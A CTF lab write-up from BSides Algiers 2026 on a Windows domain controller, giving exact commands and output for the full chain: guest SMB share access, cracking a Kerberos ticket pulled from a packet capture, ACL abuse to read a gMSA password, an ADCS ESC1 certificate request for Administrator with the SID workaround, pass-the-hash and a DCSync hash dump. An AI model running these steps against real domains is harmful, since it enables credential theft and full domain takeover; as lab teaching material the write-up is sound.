---
description: "A Medium Windows box where a guest-readable SMB share leaks a packet capture holding a Kerberos service ticket. Cracking it gives a domain user that can add itself to Helpdesk and read a gMSA's password, and that gMSA can enroll in an ADCS template open to ESC1, which hands over a certificate for Administrator."
tags: ["active-directory", "kerberoasting", "gmsa", "adcs", "esc1", "windows"]
title: "BSides-2k26: Connected Fools"
date: 2026-12-18
draft: false
---

![Connected Fools challenge card](/images/writeups/bsides-algiers-2026-connected-fools/challenge-card.png)
*746 points, rated Medium.*

Connected Fools was another of the four machines at BSides Algiers this year, an
Active Directory box by sleep_well. The same no-AI rule applied as on
[Metrics](/writeups/bsides-algiers-2026-metrics/), but this one went a lot
quicker, and the challenge description gives most of it away: "one careless
capture on the wire and the domain is yours."

## TL;DR

A guest-readable SMB share holds a packet capture with a Kerberos service
ticket in it, and cracking that ticket gives me Togomori. Togomori can add
itself to Helpdesk, Helpdesk can read the password of the `gmsa_pki$` gMSA,
and that gMSA can enroll in a certificate template open to ESC1. A certificate
for Administrator gets me the Administrator hash, and DCSync finishes the domain.

![The full chain](/images/writeups/bsides-algiers-2026-connected-fools/chain.png)
*The whole chain, from the guest share to DCSync.*

## Recon

The box is a domain controller, and the port list is the usual AD set:

```text
…/machines/connected 10.8.0.6 ❯ nxc smb 10.10.20.40
SMB  10.10.20.40  445  M04-DC01  [*] Windows Server 2022 Build 20348 x64 (name:M04-DC01) (domain:shellmates.local) (signing:True) (SMBv1:False) (DC:True)
```

So the hostname is `M04-DC01` and the domain is `shellmates.local`. Nothing to do
with that yet without credentials, so the first question on any AD box is how much
I can see without any.

## Guest access to a share

A null session can't list shares here, but the built-in `guest` account with a
blank password can, and one non-default share is readable:

```text
…/machines/connected 10.8.0.6 ❯ nxc smb 10.10.20.40 -u guest -p '' --shares
SMB  10.10.20.40  445  M04-DC01  [+] shellmates.local\guest: 
SMB  10.10.20.40  445  M04-DC01  Share           Permissions     Remark
SMB  10.10.20.40  445  M04-DC01  -----           -----------     ------
SMB  10.10.20.40  445  M04-DC01  IPC$            READ            Remote IPC
SMB  10.10.20.40  445  M04-DC01  NETLOGON                        Logon server share
SMB  10.10.20.40  445  M04-DC01  SYSVOL                          Logon server share
SMB  10.10.20.40  445  M04-DC01  Transfer        READ
```

`Transfer` isn't a default share, so that's the one to look at. It holds two files:

```text
…/machines/connected 10.8.0.6 ❯ smbclient //10.10.20.40/Transfer -U 'guest%' -c 'ls'
  network.pcap                        A     8041  Fri Dec 18 10:28:08 2026
  README.txt                          A       66  Fri Dec 18 10:17:53 2026
```

The README is a one-liner that frames the capture and names a user:

```text
IT note: packet capture from the MSSQL migration test. -Togomori
```

A packet capture left on a readable share is almost always there to be read, so I
pulled both files down.

## A kerberoast out of the capture

I opened `network.pcap` in NetworkMiner. It parses a capture into hosts, files,
sessions and credentials for you instead of making you read packets by hand, and
it understands Kerberos.

The Credentials tab had already done the work: it pulled a Kerberos TGS out of the
traffic for the service account `Togomori` and handed it over as a ready-to-crack
`$krb5tgs$` hash. Right-click the entry, hit Copy Password, and paste it into a
file.

> Kerberoasting usually means asking the DC for a service ticket yourself, because
> any domain user can request one for any account that has an SPN, and the ticket
> is encrypted with that account's password hash. Here I don't even have a user
> yet. I just have someone else's request already sitting in the capture, which is
> the same gift: a service ticket I can take offline and crack. This one uses RC4
> (etype 23), which is hashcat mode 13100.

The hash, with the long ticket blob trimmed:

```text
$krb5tgs$23$*Togomori$SHELLMATES.LOCAL$shellmates.local/Togomori*$eda92f8d1bff2cf47928f6c834e459d6$0b0dec26c4a850c5[...]145f780502752a
```

> If you'd rather stay on the command line, you can pull the ticket with tshark
> (`-T fields -e kerberos.encryptedTicketData_cipher` on the TGS-REP frame) and
> build the `$krb5tgs$` string yourself. Grab the field directly like that; the
> verbose view (`-V`) truncates long byte fields and leaves you with a corrupt
> hash.

## Cracking it

rockyou has it:

```text
…/machines/connected 10.8.0.6 ❯ hashcat -m 13100 togomori.krb5tgs ~/tools/wordlists/rockyou.txt
$krb5tgs$23$*Togomori$SHELLMATES.LOCAL$[...]:chocolate88
```

So `Togomori:chocolate88`. It works over SMB and LDAP, but WinRM is denied, so
this isn't a shell, just a domain foothold:

```text
…/machines/connected 10.8.0.6 ❯ nxc winrm 10.10.20.40 -u Togomori -p chocolate88
WINRM  10.10.20.40  5985  M04-DC01  [-] shellmates.local\Togomori:chocolate88
```

That's fine. A domain user is all BloodHound needs.

## Finding the ACL path

With Togomori's creds I collected the domain over LDAP and looked at what this
user can reach through ACLs. It wasn't a single edge, it was a chain of two:

```text
Togomori  --[AddMember]-->      Helpdesk (group)
Helpdesk  --[ReadGMSAPassword]--> gmsa_pki$ (gMSA)
```

![BloodHound: Togomori to Helpdesk to gmsa_pki$](/images/writeups/bsides-algiers-2026-connected-fools/bloodhound-path.png)
*The ACL path BloodHound drew: AddMember onto Helpdesk, then ReadGMSAPassword over the gMSA.*

Togomori can add members to the `Helpdesk` group, and `Helpdesk` is allowed to
read the managed password of a group managed service account, `gmsa_pki$`. The
name of that account is a strong hint about where this is going.

First I add myself to Helpdesk:

```text
…/machines/connected 10.8.0.6 ❯ bloodyAD -u Togomori -p chocolate88 -d shellmates.local --host 10.10.20.40 \
    add groupMember Helpdesk Togomori
[+] Togomori added to Helpdesk
```

> A gMSA (group managed service account) has its password generated and rotated by
> AD itself. Instead of anyone knowing it, the domain controls which principals are
> allowed to retrieve it, through an attribute called
> `PrincipalsAllowedToReadPassword`. Here that's set to `Helpdesk`, so the moment I
> am in Helpdesk, I am allowed to read it.

Now as a Helpdesk member I can pull the gMSA's NT hash straight over LDAP:

```text
…/machines/connected 10.8.0.6 ❯ nxc ldap 10.10.20.40 -u Togomori -p chocolate88 --gmsa
LDAP  10.10.20.40  389  M04-DC01  Account: gmsa_pki$  NTLM: f46b89d476f7e3604bd0b07a40425282  PrincipalsAllowedToReadPassword: Helpdesk
```

That `PrincipalsAllowedToReadPassword: Helpdesk` line confirms why the read worked.

## Shell as the domain: ADCS ESC1

The account is called `gmsa_pki$`, so the first thing I did with it was look at the
certificate services. certipy finds one CA and one template that stands out:

```text
…/machines/connected 10.8.0.6 ❯ certipy find -u 'gmsa_pki$@shellmates.local' -hashes :f46b89d476f7e3604bd0b07a40425282 -dc-ip 10.10.20.40
    Template Name                 : ShellmatesClientAuth
    Enabled                       : True
    Client Authentication         : True
    Enrollee Supplies Subject     : True
    Requires Manager Approval     : False
    Enrollment Rights             : SHELLMATES.LOCAL\gmsa_pki
    [!] Vulnerabilities
      ESC1   : Enrollee supplies subject and template allows client authentication.
      ESC13  : Template allows client authentication and issuance policy is linked to group 'PKI-Admins'.
      ESC15  : Enrollee supplies subject and schema version is 1.
```

Three findings on one template. I took ESC1, because it's the most direct.

> ESC1 is the classic ADCS misconfiguration. If a template lets the person asking
> for the certificate choose the subject (`Enrollee Supplies Subject`), allows
> client authentication, and doesn't need manager approval, then I can request a
> certificate and put someone else's name on it. The CA signs it anyway, and now I
> hold a certificate that says I am that person. Point it at a Domain Admin and you
> get a Domain Admin certificate. `gmsa_pki$` has enrollment rights on this
> template, which is exactly what I just stole.

So I requested a certificate for `administrator`:

```text
…/machines/connected 10.8.0.6 ❯ certipy req -u 'gmsa_pki$@shellmates.local' -hashes :f46b89d476f7e3604bd0b07a40425282 \
    -ca shellmates-CA -template ShellmatesClientAuth -upn administrator@shellmates.local
[*] Got certificate with UPN 'administrator@shellmates.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
```

The certificate came back, but authenticating with it failed:

```text
…/machines/connected 10.8.0.6 ❯ certipy auth -pfx administrator.pfx -dc-ip 10.10.20.40
[-] Object SID mismatch
```

> This is newer behaviour worth knowing about. After the 2022 certificate mapping
> hardening (KB5014754), domain controllers want the certificate to carry the
> target's SID, not just their name, before they trust it for authentication. A
> UPN-only certificate gets rejected with "Object SID mismatch". The fix is to put
> the SID in the request with `-sid`.

I grabbed Administrator's SID from the data I already collected and asked again,
this time with `-sid`:

```text
…/machines/connected 10.8.0.6 ❯ certipy req -u 'gmsa_pki$@shellmates.local' -hashes :f46b89d476f7e3604bd0b07a40425282 \
    -ca shellmates-CA -template ShellmatesClientAuth \
    -upn administrator@shellmates.local \
    -sid S-1-5-21-2000290428-1011340447-1377300857-500 -out administrator_sid

…/machines/connected 10.8.0.6 ❯ certipy auth -pfx administrator_sid.pfx -dc-ip 10.10.20.40
[*] Got TGT
[*] Got hash for 'administrator@shellmates.local': aad3b435b51404eeaad3b435b51404ee:c2c84c1fdfdfc0e08dfd881cad052129
```

> Worth a mention since many ESC1 walkthroughs assume the CA's web enrollment page:
> web enrollment (HTTP and HTTPS) is disabled on this CA, so certipy enrolled over
> RPC instead. The attack doesn't need the web endpoint.

That's Administrator's NT hash. Pass-the-hash confirms it, and from there I DCSync
the whole domain:

```text
…/machines/connected 10.8.0.6 ❯ nxc smb 10.10.20.40 -u Administrator -H c2c84c1fdfdfc0e08dfd881cad052129 --ntds
SMB  10.10.20.40  445  M04-DC01  [+] shellmates.local\Administrator:c2c84c1fdfdfc0e08dfd881cad052129 (Pwn3d!)
SMB  10.10.20.40  445  M04-DC01  Administrator:500:aad3b435b51404eeaad3b435b51404ee:c2c84c1fdfdfc0e08dfd881cad052129:::
SMB  10.10.20.40  445  M04-DC01  krbtgt:502:aad3b435b51404eeaad3b435b51404ee:602f9142163c79283cb0048ec35d303d:::
[...]
```

`krbtgt` in hand, the domain is done.

And the flag:

```text
shellmates{c3rt1f13d_sh4d0w_m0n4rch_rul3s_th3_d0m41n_w1th_3sc13}
```

## The intended path: ESC13

certipy flagged ESC13 on the same template, and that was the author's planned
route. It's worth understanding why both show up on one template.

> ESC13 abuses a template whose issuance policy is linked to a group. When a
> certificate is issued from such a template, the holder effectively acts with that
> group's rights. On this box the template is linked to `PKI-Admins`, so enrolling
> once would give me PKI-Admins access, and from there a path to the domain.

So the intended chain was: reach `gmsa_pki$` the same way, enroll from
`ShellmatesClientAuth`, and ride the issuance policy into `PKI-Admins`. The reason
ESC1 also worked is that the same template still had `Enrollee Supplies Subject`
turned on with a client-authentication EKU and no manager approval. That is
textbook ESC1, and it let me name Administrator directly instead of going through
the PKI-Admins group first. One misconfigured template, two ways in, and ESC1 is
the shorter one. The ESC13 setup was deliberate; the ESC1 exposure looks like it
was left on by accident.
